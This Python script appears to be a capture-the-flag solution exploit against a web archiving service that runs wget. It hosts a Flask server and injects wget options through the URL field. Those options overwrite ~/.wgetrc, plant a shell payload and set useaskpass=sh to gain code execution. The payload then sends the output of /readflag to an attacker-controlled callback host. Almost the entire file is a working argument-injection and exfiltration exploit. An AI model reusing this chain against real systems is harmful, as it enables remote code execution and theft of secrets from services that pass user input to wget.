#!/usr/bin/env python3
import shlex
import threading

import requests
from flask import Flask, request
from werkzeug.serving import make_server


TARGET = 'http://localhost:5000'
PUBLIC_URL = 'http://host.docker.internal:1337'  # cloudflared --url localhost:1337
LISTEN_PORT = 1337

app = Flask(__name__)
flag = None
flag_received = threading.Event()
s = requests.Session()


@app.get('/config_setup')
def config_setup():
    return """output_document=~/.wgetrc
input=url_setup.txt"""


@app.get('/url_setup.txt')
def url_setup():
    return f'{PUBLIC_URL}/wgetrc_setup'


@app.get('/wgetrc_setup')
def wgetrc_setup():
    return """\
dir_prefix=Username for 'https:
input=url_shell.txt"""


@app.get('/url_shell.txt')
def url_shell():
    return f'{PUBLIC_URL}/shell.sh'


@app.get('/config_askpass')
def config_askpass():
    return """\
output_document=~/.wgetrc
input=url_askpass.txt"""


@app.get('/url_askpass.txt')
def url_askpass():
    return f'{PUBLIC_URL}/wgetrc_askpass'


@app.get('/wgetrc_askpass')
def wgetrc_askpass():
    return 'useaskpass=sh'


@app.get('/shell.sh')
def shell_payload():
    callback = f'{PUBLIC_URL}/flag'
    shell = f"""\
rm -f ~/.wgetrc
wget -qO /dev/null --post-data="$(/readflag give me the flag)" {shlex.quote(callback)}"""
    return shell


@app.post('/flag')
def receive_flag():
    global flag
    flag = request.get_data(as_text=True).strip()
    flag_received.set()
    return ''


def exploit(target):
    def post(path, data=None):
        response = s.post(target + path, data=data)
        response.raise_for_status()
        return response.text

    def archive(value, allow_failure=False):
        response = post('/archive', {'url': value})
        if not allow_failure and 'Successfully archived' not in response:
            raise RuntimeError(f'Failed to archive {value!r}')

    if 'Session started' not in post('/start'):
        raise RuntimeError('Failed to start a session')

    # Download files we will use
    for path in [
        '/config_setup',
        '/config_askpass',
        '/url_setup.txt',
        '/url_shell.txt',
        '/url_askpass.txt',
    ]:
        archive(PUBLIC_URL + path)

    # Write ~/.wgetrc
    archive('--config=config_setup')
    # Create "Username for 'https:/" directory
    archive('', allow_failure=True)
    # Write "example.com': " file with shell payload
    archive("-OUsername for 'https:/example.com': ")
    # Set `useaskpass` wgetrc option to `sh`
    archive('--config=config_askpass')
    # Trigger shell using askpass prompt command
    archive('https://example.com', allow_failure=True)


def main():
    server = make_server('0.0.0.0', LISTEN_PORT, app)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()

    try:
        exploit(TARGET)
        if not flag_received.wait(5):
            raise RuntimeError('Payload ran without returning the flag')
        print(flag)
    finally:
        server.shutdown()


if __name__ == '__main__':
    main()
